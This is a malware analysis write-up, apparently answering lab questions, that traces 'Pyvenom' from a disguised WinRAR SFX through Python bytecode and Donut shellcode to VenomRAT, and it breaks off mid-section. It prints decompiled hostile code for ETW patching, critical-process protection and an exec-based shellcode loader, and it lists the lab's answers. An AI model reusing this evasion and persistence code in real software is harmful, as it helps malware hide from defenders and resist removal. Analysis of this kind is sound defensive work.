---
title: "Pyvenom — Malware Analysis Writeup"
published: 2026-11-27
description: "Static analysis of Pyvenom: WinRAR SFX dropper, Python bytecode payload, ETW patching, ProcessBreakOnTermination, and a Donut shellcode loader leading to VenomRAT"
author: "0xV3n0m"
category: "Malware Analysis"
tags: ["Malware Analysis", "Windows", "Reverse Engineering", "Python"]
image: "/assets/img/pyvenom_banner.png"
draft: false
lang: "eng"
---
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Press+Start+2P&display=swap" rel="stylesheet">
<div style="line-height:1.9; font-size:21px; direction:ltr;">

<h1 style="color:#9a3ba6; font-family: 'Press Start 2P', 'system-ui'"><b>Pyvenom</b></h1>
<hr>

<p>
<b>بسم الله، الحمد لله حمدًا طيبًا مباركًا يليق بجلاله وعظيم سلطانه، والصلاة والسلام على نبينا محمد ﷺ، الذي بلّغ الرسالة وأدّى الأمانة وجاهد في الله حق جهاده.</b>
</p>

<p>
I'm <b style="color:cornflowerblue;">Ahmed Allah Mohamed</b>, aka <b style="color:cornflowerblue;">0x_V3N0M</b>.
</p>

<p>
Some malware doesn't try to look dangerous. It tries to look boring: a document, a system process, a file you've seen a hundred times. Pyvenom starts exactly like that. On the surface it is a harmless self-extracting archive, but the Scenario hints at a much longer story hiding behind it, one that ends with a full-featured remote access tool phoning home.
</p>

<p>
My job here is simple: follow the trail, one layer at a time, and see where it leads.
</p>

<p>
<b style="color:cornflowerblue;">Enough talking, let's dive in.</b>
</p>

<img src="/assets/img/pyvenom_wel.gif" alt="Wel" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<hr>

<p>
The sample arrived as a single file named <code style="color:chartreuse;">Microsoft Word (2)_docx.exe</code>, preceded by a garbled prefix that looks like a non-Latin filename that did not survive the encoding. The <code style="color:chartreuse;">_docx</code> in the name and the <code style="color:chartreuse;">.exe</code> at the end already suggest a lure: something meant to look like a document.
</p>

<p>
Before running anything (and I never ran it), I opened the file in Detect It Easy to see what I was dealing with.
</p>

<p>
DIE identified a 64-bit GUI PE of about 8 MiB, built with the Microsoft linker and Visual C/C++. The interesting parts were lower in the output: a heuristic packer flag for "SFX + Section #6 (.rsrc) compressed + High entropy", an explicit <code style="color:chartreuse;">SFX: WinRAR</code> detection, and a RAR (5) archive stored in the overlay, starting at offset <code style="color:chartreuse;">0x00354400</code> with a size of <code style="color:chartreuse;">0x004bc0d4</code>.
</p>

<img src="/assets/img/pyvenom_solve1.png" alt="solve1" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 1: Detect It Easy flags the file as a WinRAR SFX with a RAR5 archive in the overlay.</i>
</p>

<p>
So the file is not a document and not a normal program either: it is a self-extracting executable, a small PE stub with an archive appended to it.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q1 — What type of archive is used as the dropper in this sample?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
SFX
```

<hr>

<p>
An SFX archive is more than data. It carries a small script in its archive comment that tells the stub where to extract and what to run afterwards. Since the DIE output already told me this was a RAR5 inside a WinRAR SFX, I asked 7-Zip to list it:
</p>

```bash
7z l 'ä«¬p¼Ñ¡G Microsoft Word (2)_docx.exe'
```

<p>
7-Zip confirmed the archive type as <code style="color:chartreuse;">Rar5</code>, located at offset <code style="color:chartreuse;">3490816</code> with a physical size of <code style="color:chartreuse;">4964564</code> bytes and 25 blocks, not encrypted. More importantly, it printed the archive comment, which begins with the line "The comment below contains SFX script commands". Inside it sits the whole execution plan, in plain text:
</p>

```
Path=%USERPROFILE%\appi
Setup=appi\pythonw.exe appi\svchost.pycSilent=1O
verwrite=1
```

<img src="/assets/img/pyvenom_solve2.png" alt="Solve2" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 2: The SFX script embedded in the archive comment, with the extraction path highlighted.</i>
</p>

<p>
The <code style="color:chartreuse;">Path</code> directive is the one that answers where the payload goes, and it is expanded at run time by the SFX stub, so each victim gets their own copy under their own profile.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q2 — Which directory does the script use to unpack the payload?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
%USERPROFILE%\appi
```

<p>
The location is a good choice from the attacker's side: <code style="color:chartreuse;">%USERPROFILE%</code> is writable without administrator rights, and the folder name <code style="color:chartreuse;">appi</code> is short and unremarkable. The other directives complete the picture. <code style="color:chartreuse;">Silent=1</code> hides the extraction UI, and <code style="color:chartreuse;">Overwrite=1</code> replaces any existing files without prompting, so the victim sees nothing and a re-run simply refreshes the dropper's files.
</p>

<hr>

<p>
The line that matters most in the SFX script is <code style="color:chartreuse;">Setup=</code>. It is the command the stub runs once extraction finishes, and it has two parts: a program, and an argument handed to it.
</p>

```
Setup=appi\pythonw.exe appi\svchost.pyc
```

<img src="/assets/img/pyvenom_solve3.png" alt="Solve3" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 3: The <code style="color:chartreuse;">Setup</code> directive, with the program being launched highlighted.</i>
</p>

<p>
The program is <code style="color:chartreuse;">pythonw.exe</code>, the windowless Python interpreter. It is a real, unmodified-looking interpreter shipped inside the archive. Further down the same 7-Zip listing, next to it, sit the files a portable Python needs: <code style="color:chartreuse;">python39.dll</code>, <code style="color:chartreuse;">vcruntime140.dll</code>, <code style="color:chartreuse;">libffi-7.dll</code> and a set of <code style="color:chartreuse;">.pyd</code> extension modules. The attacker did not write a native loader. They bundled a complete Python runtime and let it run their script.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q3 — Which executable is launched by the script as part of its setup command?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
pythonw.exe
```

<hr>

<p>
The <code style="color:chartreuse;">Setup</code> line has one more piece. After <code style="color:chartreuse;">pythonw.exe</code> comes its argument, and that argument is the file the interpreter will actually run.
</p>

```
Setup=appi\pythonw.exe appi\svchost.pyc
```

<img src="/assets/img/pyvenom_solve4.png" alt="Solve4" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 4: The argument of the <code style="color:chartreuse;">Setup</code> directive, <code style="color:chartreuse;">svchost.pyc</code>, highlighted.</i>
</p>

<p>
The argument is <code style="color:chartreuse;">svchost.pyc</code>. Two details stand out. First, the extension: <code style="color:chartreuse;">.pyc</code> is compiled Python bytecode, not source, so the script is not readable as text and has to be decompiled before it can be analyzed. Second, the name: <code style="color:chartreuse;">svchost</code> is a legitimate Windows process name, borrowed here so that a casual look at a process list or a folder listing might pass it by.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q4 — Which file serves as the primary payload?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
svchost.pyc
```

<hr>

<p>
<code style="color:chartreuse;">svchost.pyc</code> is compiled Python, so there is no source code to read. But compiled bytecode is not anonymous: when Python compiles a script it records, inside every code object, the path of the file it was compiled from. That path survives into the <code style="color:chartreuse;">.pyc</code> and often says something about whoever built it.
</p>

<p>
Instead of decompiling, I went straight to the bytes. I opened <code style="color:chartreuse;">svchost.pyc</code> in HxD and scrolled through the data region until a readable string stood out. At offset <code style="color:chartreuse;">0x417</code>, highlighted in the figure, sits a 36-byte selection that decodes to a Windows path.
</p>

<img src="/assets/img/pyvenom_solve5.png" alt="Solve5" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 5: HxD showing the embedded source path inside <code style="color:chartreuse;">svchost.pyc</code>, highlighted at offset <code style="color:chartreuse;">0x417</code>.</i>
</p>

<p>
The path points to a drive <code style="color:chartreuse;">E:</code> and ends in <code style="color:chartreuse;">payload.py</code>, a different name from the <code style="color:chartreuse;">svchost.pyc</code> the malware ships under. So the file was written as <code style="color:chartreuse;">payload.py</code>, compiled, and renamed to look like a system process.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q5 — What is the original source file path embedded in the bytecode?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
E:\code2\AVE\VA\no3\appi\payload.py
```

<hr>

<p>
A <code style="color:chartreuse;">.pyc</code> file begins with a 16-byte header, and one of its fields is a timestamp: the modification time of the source script when Python compiled it. For an analyst this is a free piece of metadata, as long as it is read as what it is, a value the author's build produced and not something the malware computed at run time.
</p>

<p>
I uploaded <code style="color:chartreuse;">svchost.pyc</code> to PyLingual, which identified it as Python 3.9 bytecode and printed the header fields at the top of its output.
</p>

<img src="/assets/img/pyvenom_solve6.png" alt="solve6" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 6: PyLingual's output for <code style="color:chartreuse;">svchost.pyc</code>, showing (1) the service, (2) the detected Python version, and (3) the source timestamp.</i>
</p>

<p>
The tool reports <code style="color:chartreuse;">Source timestamp: 2026-09-01 07:14:52 UTC (1788246892)</code>, and the same output repeats the internal filename <code style="color:chartreuse;">payload.py</code> from the previous section. The decompilation itself ended with a "Compilation Error" banner, so parts of the recovered code are incomplete; the header information does not depend on that.
</p>

<p>
I also read the raw header myself to avoid relying on the tool: <code style="color:chartreuse;">610d0d0a 00000000 6c7b966a</code>. The first four bytes are the Python 3.9 magic number, the flags field is zero (so the next field is a plain timestamp, not a hash), and <code style="color:chartreuse;">6c7b966a</code> read as little-endian is <code style="color:chartreuse;">0x6a967b6c</code>, which is <code style="color:chartreuse;">1788246892</code>. That is <code style="color:chartreuse;">2026-09-01 07:14:52</code> in UTC.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q6 — What is the exact compilation timestamp of the payload script?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
2026-09-01 07:14:52
```

<hr>

<p>
With the decompiled script open in a text editor, the first thing I noticed was how little it wanted to be searched. Running <code style="color:chartreuse;">strings</code> on the payload for anything interesting would have found nothing useful, because the author breaks the important names into fragments and glues them together only at run time.
</p>

<p>
The top of the script defines the two helpers behind this:
</p>

```python
_K = 101_x = lambda b: bytes((c ^ _K for c in b)).decode()def _s(*parts):    return ''.join(parts)
```

<p>
<code style="color:chartreuse;">_s</code> simply concatenates its arguments, so a name like <code style="color:chartreuse;">pythonw.exe</code> is stored as <code style="color:chartreuse;">'pyth', 'onw', '.exe'</code>. <code style="color:chartreuse;">_x</code> is a single-byte XOR decoder with the key <code style="color:chartreuse;">101</code>, used for strings that are stored as raw bytes rather than fragments. Right below them, the script builds its working set of names this way: the interpreter (<code style="color:chartreuse;">_PYW</code>), the payload (<code style="color:chartreuse;">_PYC</code>), the guardian module (<code style="color:chartreuse;">_GPYC</code>), the watchdog script (<code style="color:chartreuse;">_WD</code>), and two bookkeeping files, <code style="color:chartreuse;">_LOCK</code> and <code style="color:chartreuse;">_MPID</code>.
</p>

<img src="/assets/img/pyvenom_solve7.png" alt="Solve7" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 7: The helper functions and the fragmented names at the top of the decompiled script, with the <code style="color:chartreuse;">_LOCK</code> definition highlighted (line 28).</i>
</p>

<p>
The highlighted line builds the lock file's name:
</p>

```python
_LOCK = _s('.pay', 'load', '_ins', 'tanc', 'e.lo', 'ck')
```

<p>
Joining the six fragments by hand gives <code style="color:chartreuse;">.payload_instance.lock</code>. The leading dot is worth noting, since it hides the file from casual directory listings on Unix-style tools, though on Windows it carries no special meaning. The next line, <code style="color:chartreuse;">_MPID</code>, follows the same pattern and produces <code style="color:chartreuse;">.payload_main.pid</code>, but that name ends in <code style="color:chartreuse;">.pid</code>, which points to a file that stores a process ID, not one used as a lock.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q7 — Which file is created to ensure that only a single instance of the payload is running?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
.payload_instance.lock
```

<hr>

<p>
Before the payload does anything loud, it deals with the one thing that could record it. Windows ships a tracing facility called ETW (Event Tracing for Windows), and many security products build their behavioral telemetry on top of it. Every time a process emits a trace event, it calls <code style="color:chartreuse;">EtwEventWrite</code> inside <code style="color:chartreuse;">ntdll.dll</code>. If that function stops working inside the malware's own process, the process stops generating events.
</p>

<p>
The decompiled function that does this opens with a docstring, and the author left it in the bytecode. I found it in HxD at offset <code style="color:chartreuse;">0x1C77</code>, where a 9-byte selection reads <code style="color:chartreuse;">ret(0xC3)</code>. The text around it names the target, <code style="color:chartreuse;">Patch ntdll!EtwEventWrite</code>, and mentions ETW and EDR. The rest is non-Latin text that HxD shows as noise, which is most likely because it is UTF-8 being decoded as Windows ANSI.
</p>

<img src="/assets/img/pyvenom_solve8.png" alt="solve8" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 8: HxD showing the docstring embedded in <code style="color:chartreuse;">svchost.pyc</code>, with <code style="color:chartreuse;">ret(0xC3)</code> highlighted at offset <code style="color:chartreuse;">0x1C77</code>.</i>
</p>

<p>
The code behind that comment is short:
</p>

```python
        import ctypes
        ntdll = ctypes.WinDLL(_x(b'\x0b\x11\x01\t\t'))
        addr = ctypes.cast(ctypes.windll.kernel32.GetProcAddress(ctypes.windll.kernel32.GetModuleHandleW(_x(b'\x0b\x11\x01\t\tK\x01\t\t')), b'EtwEventWrite'), ctypes.c_void_p).value
        if not addr:
            return False
        else:
            old_prot = ctypes.c_ulong(0)
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 1, 64, ctypes.byref(old_prot))
            ctypes.cast(addr, ctypes.POINTER(ctypes.c_ubyte))[0] = 195
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 1, old_prot, ctypes.byref(old_prot))
            return True
    except Exception:
        return False
```

<p>
Here the <code style="color:chartreuse;">_x</code> helper from the previous section earns its keep: the library name is stored as XOR-encoded bytes, and decoding them with the key <code style="color:chartreuse;">101</code> gives <code style="color:chartreuse;">ntdll.dll</code>. The function then resolves the address of <code style="color:chartreuse;">EtwEventWrite</code>, makes the first byte writable (<code style="color:chartreuse;">64</code> is <code style="color:chartreuse;">0x40</code>, <code style="color:chartreuse;">PAGE_EXECUTE_READWRITE</code>), overwrites it with <code style="color:chartreuse;">195</code>, and restores the original protection. <code style="color:chartreuse;">195</code> is <code style="color:chartreuse;">0xC3</code>.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q8 — Which assembly instruction is written to the first byte of EtwEventWrite to silence ETW logging?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
ret
```

<hr>

<p>
Silencing ETW hides the malware. The next function makes it hard to remove. Its trick is to ask Windows to treat the process as critical, so that if anyone terminates it, the whole system goes down with it.
</p>

<p>
The function (decompiled around lines 253 to 278 of the script) works in two steps. First it enables a privilege on its own process token:
</p>

```python
hProcess = ctypes.windll.kernel32.GetCurrentProcess()
            if not ctypes.windll.advapi32.OpenProcessToken(hProcess, TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, ctypes.byref(hToken)):
                return False
            else:
                luid = LUID()
                if not ctypes.windll.advapi32.LookupPrivilegeValueW(None, SE_DEBUG_NAME, ctypes.byref(luid)):
                    ctypes.windll.kernel32.CloseHandle(hToken)
                    return False
                else:
                    tp = TOKEN_PRIVILEGES()
                    tp.PrivilegeCount = 1
                    tp.Privileges[0].Luid = luid
                    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED
                    ctypes.windll.advapi32.AdjustTokenPrivileges(hToken, False, ctypes.byref(tp), ctypes.sizeof(tp), None, None)
                    ctypes.windll.kernel32.CloseHandle(hToken)
                    ProcessBreakOnTermination = 29
                    BreakOnTermination = ctypes.c_ulong(1)
                    result = ntdll.NtSetInformationProcess(hProcess, ProcessBreakOnTermination, ctypes.byref(BreakOnTermination), ctypes.sizeof(BreakOnTermination))
```

<p>
<code style="color:chartreuse;">SE_DEBUG_NAME</code> is the name of <code style="color:chartreuse;">SeDebugPrivilege</code>, so the payload is enabling debug privilege before doing anything else. Only then does it make the call that matters:
</p>

```python
                    ProcessBreakOnTermination = 29
                    BreakOnTermination = ctypes.c_ulong(1)
                    result = ntdll.NtSetInformationProcess(hProcess, ProcessBreakOnTermination, ctypes.byref(BreakOnTermination), ctypes.sizeof(BreakOnTermination))
                    if result == 0:
                        print('[+] process protected (critical)')
```

<img src="/assets/img/pyvenom_solve9.png" alt="solve9" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 9: The <code style="color:chartreuse;">NtSetInformationProcess</code> call with <code style="color:chartreuse;">ProcessBreakOnTermination</code> highlighted (line 270), preceded by the privilege setup.</i>
</p>

<p>
The second argument of <code style="color:chartreuse;">NtSetInformationProcess</code> is the information class, and the script names it <code style="color:chartreuse;">ProcessBreakOnTermination</code> and assigns it the value <code style="color:chartreuse;">29</code>. The data passed is a <code style="color:chartreuse;">c_ulong</code> set to <code style="color:chartreuse;">1</code>, which switches the behavior on. The function returns success when the NTSTATUS result is <code style="color:chartreuse;">0</code>, and the author's own print statement describes the outcome as the process being "protected (critical)".
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q9 — Which PROCESSINFOCLASS enumeration value is used to ensure the system crashes if the process is terminated?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
ProcessBreakOnTermination
```

<hr>

<p>
The payload script does not carry its shellcode in plain sight. Near the end of the file it defines a large string, <code style="color:chartreuse;">COMPRESSED_LOADER</code>, and two small functions that unwrap it:
</p>

```python
def restore_loader():
    data = base64.b85decode(COMPRESSED_LOADER.encode('ascii'))
    data = xor(data, XOR_KEY)
    return lzma.decompress(data).decode('utf-8')
def run_shellcode():
    loader_code = restore_loader()
    exec_globals = {'ctypes': ctypes, 'wintypes': wintypes, 'sys': sys}
    exec(loader_code, exec_globals)
```

<img src="/assets/img/pyvenom_solve10.png" alt="Solve10" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 10: <code style="color:chartreuse;">restore_loader()</code> and <code style="color:chartreuse;">run_shellcode()</code> in the decompiled script.</i>
</p>

<p>
Three layers protect the blob: Base85, a single-byte XOR (<code style="color:chartreuse;">XOR_KEY = 85</code>), and LZMA. The result is Python source that the malware passes straight to <code style="color:chartreuse;">exec</code>. I never ran it.
</p>

<p>
<b style="color:cornflowerblue;">Step 1: decode the loader offline.</b> I wrote a short script that pulls <code style="color:chartreuse;">COMPRESSED_LOADER</code> out of the decompiled file, applies the same three layers in the same order, and, where the malware would call <code style="color:chartreuse;">exec</code>, writes the result to a text file instead.
</p>

```python
data = base64.b85decode(blob.encode("ascii"))     # 1) base85
data = bytes(b ^ XOR_KEY for b in data)           # 2) XOR 85
code = lzma.decompress(data).decode("utf-8")      # 3) lzma
```

<p>
The output was a 340,068-character script that I could read as plain text.
</p>

<img src="/assets/img/pyvenom_solve10_2.png" alt="Solve10_2" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 11: The decoding script and its output (<code style="color:chartreuse;">340068</code>).</i>
</p>

<p>
<b style="color:cornflowerblue;">Step 2: read the loader without running it.</b> The decoded script is a classic shellcode injector. It allocates executable memory with <code style="color:chartreuse;">VirtualAlloc</code>, copies the bytes in with <code style="color:chartreuse;">RtlMoveMemory</code>, starts a thread on them with <code style="color:chartreuse;">CreateThread</code>, and waits. Nearly all of its size is a single <code style="color:chartreuse;">bytearray([...])</code>. Nothing in the injector decrypts anything further, so the three layers above are the entire "decryption" the question refers to.
</p>

<img src="/assets/img/pyvenom_solve10_3.png" alt="Solve10_3" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 12: Head and tail of <code style="color:chartreuse;">loader_decoded.py</code>, showing the <code style="color:chartreuse;">bytearray</code> and the <code style="color:chartreuse;">VirtualAlloc</code> → <code style="color:chartreuse;">CreateThread</code> sequence.</i>
</p>

<p>
<b style="color:cornflowerblue;">Step 3: extract the shellcode as data.</b> Rather than executing anything, I parsed the file with Python's <code style="color:chartreuse;">ast</code> module and read the list literal as numbers only:
</p>

```python
import ast, hashlib

src = open("loader_decoded.py", encoding="utf-8").read()
tree = ast.parse(src)

for node in ast.walk(tree):
    if isinstance(node, ast.Assign) and getattr(node.targets[0], "id", "") == "shellce":
      sc = bytes(ast.literal_eval(node.value.args[0]))   
      break

open("shellcode.bin", "wb").write(sc)
print("shellcode.bin :", len(sc), "bytes")        
print("md5           :", hashlib.md5(sc).hexdigest())
```

<p>
This produced <code style="color:chartreuse;">shellcode.bin</code> (56,455 bytes), which I then inspected.
</p>

<img src="/assets/img/pyvenom_solve10_4.png" alt="Solve10_4" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 13: The extraction script and its output.</i>
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q10 — Which shellcode generator was used to create the payload after decryption?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
Donut
```

<p>
The extracted <code style="color:chartreuse;">shellcode.bin</code> is not a program you can open directly. A Donut blob is a small loader, a configuration structure, and the payload it will load, packed back to back. To pull the payload out without running any of it, I used Volexity's <code style="color:chartreuse;">donut-decryptor</code>, which parses the blob as data and writes the pieces to disk.
</p>

```bash
donut-decryptor shellcode.bin
```

<p>
The tool's log shows what it found. It identified the layout as <code style="color:chartreuse;">1.0_64</code> with instance version <code style="color:chartreuse;">1.0</code>, located the instance at offset <code style="color:chartreuse;">0x5</code>, and reported <code style="color:chartreuse;">No encryption, setting instance to raw instance</code>: the Donut configuration inside this sample is stored in the clear, so there was nothing to decrypt before extraction. It then wrote two files next to the input, <code style="color:chartreuse;">mod_shellcode.bin</code> (the module) and <code style="color:chartreuse;">inst_shellcode.bin</code> (the instance metadata), and finished with <code style="color:chartreuse;">Parsed: 1 of 1 attempted files</code>.
</p>

<img src="/assets/img/pyvenom_solve11_2.png" alt="Solve11_2" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 11: <code style="color:chartreuse;">donut-decryptor</code> run against <code style="color:chartreuse;">shellcode.bin</code>, with the module and instance files it wrote.</i>
</p>

<p>
The module is the payload the shellcode exists to load, so it is the file the question is about. I measured it with <code style="color:chartreuse;">wc -c mod_shellcode.bin</code>, which returned 51,712 bytes.
</p>

<img src="/assets/img/pyvenom_solve11_3.png" alt="Solve11_3" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q11 — How many bytes does the file weigh that resulted from decrypting the shellcode?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
51712
```

<hr>

<p>
With the module on disk, the last step of this stage is to fingerprint it. A hash gives the file a stable identity: it can be searched on public services, shared in a report, and used to confirm that two analysts are looking at the same bytes.
</p>

```bash
md5sum mod_shellcode.bin
```

<img src="/assets/img/pyvenom_solve12.png" alt="Solve12" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 12: <code style="color:chartreuse;">md5sum</code> run on <code style="color:chartreuse;">mod_shellcode.bin</code>, with the hash highlighted.</i>
</p>

<p>
The command printed <code style="color:chartreuse;">4449256cb7b7cfbe70a8e0cc313b1bdd</code> next to the file name. This is the hash of the extracted module, the same file measured in the previous section, and not of the larger <code style="color:chartreuse;">shellcode.bin</code> it came from.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q12 — What is the MD5 hash of the file obtained after decrypting the shellcode?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
4449256cb7b7cfbe70a8e0cc313b1bdd
```

<hr>

<p>
he extracted module is the end of the shellcode stage, and the question asks what it is. The head of the file already answers the first half: <code style="color:chartreuse;">mod_shellcode.bin</code> begins with <code style="color:chartreuse;">4d 5a</code> (<code style="color:chartreuse;">MZ</code>) and a valid DOS header whose <code style="color:chartreuse;">e_lfanew</code> field points to <code style="color:chartreuse;">0x80</code>, so it is a Portable Executable and not an opaque blob.
</p>

<img src="/assets/img/pyvenom_solve13.png" alt="Solve13" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p>
I renamed a copy to <code style="color:chartreuse;">PyVenom.exe</code> so my tools would accept it, and opened it in dnSpy, which decompiled it into readable C#. That only works for a .NET assembly, which fits what the shellcode's own strings suggested earlier: it references <code style="color:chartreuse;">mscoree</code> and the <code style="color:chartreuse;">v4.0.30319</code> runtime version.
</p>

<img src="/assets/img/pyvenom_solve13_2.png" alt="Solve13_2." style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q13 — Which malware family is identified as the final payload extracted from the Donut shellcode?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
VenomRAT
```

<hr>

<p>
Opening the module in dnSpy, the assembly identifies itself as <code style="color:chartreuse;">tempClient</code> (version 1.0.7.0), and its code is organized into namespaces such as <code style="color:chartreuse;">Client.Algorithm</code>, <code style="color:chartreuse;">Client.Connection</code> and <code style="color:chartreuse;">Client.Helper</code>. The first place I looked was <code style="color:chartreuse;">Client.Algorithm</code>, since an RAT that talks to a server over an encrypted channel needs one class that owns the cryptography. It holds a single class, <code style="color:chartreuse;">Aes256</code>.
</p>

<p>
Its constructor takes one argument, a <code style="color:chartreuse;">masterKey</code> string, rejects it if it is null or empty, and then derives two keys from it in one block:
</p>

```csharp
			using (Rfc2898DeriveBytes rfc2898DeriveBytes = new Rfc2898DeriveBytes(masterKey, Aes256.Salt, 50000))
			{
				this._key = rfc2898DeriveBytes.GetBytes(32);
				this._authKey = rfc2898DeriveBytes.GetBytes(64);
			}
```

<img src="/assets/img/pyvenom_solve14_1.png" alt="Solve14_1" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 14: The <code style="color:chartreuse;">Aes256</code> constructor in dnSpy. The <code style="color:chartreuse;">Salt</code> argument of <code style="color:chartreuse;">Rfc2898DeriveBytes</code> is highlighted.</i>
</p>

<p>
<code style="color:chartreuse;">Rfc2898DeriveBytes</code> is .NET's implementation of PBKDF2. The password is the <code style="color:chartreuse;">masterKey</code>, the iteration count is 50,000, and the third input is a salt taken from a static field. From a single derivation the class pulls 32 bytes for <code style="color:chartreuse;">_key</code>, the AES-256 encryption key, and 64 more for <code style="color:chartreuse;">_authKey</code>, which the class uses for message authentication (a <code style="color:chartreuse;">HmacSha256Length</code> constant of 32 sits next to them). A salt exists so that the same password does not always produce the same key, but here it is a fixed value in the binary, which makes it a useful marker for the family.
</p>

<p>
Following <code style="color:chartreuse;">Salt</code> to its definition, near the bottom of the class, gives the value directly:
</p>

```csharp
private static readonly byte[] Salt = Encoding.ASCII.GetBytes("DcRatByqwqdanchun");
```

<img src="/assets/img/pyvenom_solve14_2.png" alt="Solve14_2" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 15: The definition of <code style="color:chartreuse;">Aes256.Salt</code>, a 17-character ASCII string.</i>
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q14 — Which salt is used for key derivation?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
DcRatByqwqdanchun
```

<hr>

<p>
Most malware wants to be sure it is the only copy running, and this RAT does it with a named mutex. The method that creates it is <code style="color:chartreuse;">MutexControl.CreateMutexWithAdminCheck</code>, and the name it builds depends on who is running the process:
</p>

```csharp
		public static bool CreateMutexWithAdminCheck()
		{
			string text = Settings.MTX;
			if (MutexControl.IsAdmin())
			{
				text += "_Admin";
			}
			else
			{
				text += "_User";
			}
			bool flag;
			MutexControl.currentApp = new Mutex(true, text, ref flag);
```

<img src="/assets/img/pyvenom_solve15_1.png" alt="Solve15_1" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 16: <code style="color:chartreuse;">CreateMutexWithAdminCheck</code> in dnSpy.</i>
</p>

<p>
The suffix is easy to read: <code style="color:chartreuse;">_Admin</code> for an elevated process, <code style="color:chartreuse;">_User</code> otherwise. The prefix is the hard part. <code style="color:chartreuse;">Settings.MTX</code> is not a readable name. It is a Base64 string of 88 characters, which means the RAT stores its configuration encrypted:
</p>

<p>
csharp
</p>

```csharp
public static string MTX = "6GZRpjOezIbB3PDCEW50Wv94mpN0RITAZ/++VIlWZCMeCkdU/slqbuvDPFxbpZylBq9gTIgrV9Ae9Mi893BILg==";
```

<p style="text-align:center;">
<i>Figure 17: The encrypted <code style="color:chartreuse;">MTX</code> field in the <code style="color:chartreuse;">Settings</code> class.</i>
</p>

<p>
To read it I needed the <code style="color:chartreuse;">masterKey</code> that feeds the <code style="color:chartreuse;">Aes256</code> constructor from the previous section. The <code style="color:chartreuse;">Settings</code> class has a <code style="color:chartreuse;">Key</code> field that is itself Base64, and the code decodes it to a UTF-8 string before use:
</p>

```csharp
Settings.Key = Encoding.UTF8.GetString(Convert.FromBase64String(Settings.Key));Settings.aes256 = new Aes256(Settings.Key);
```

<p>
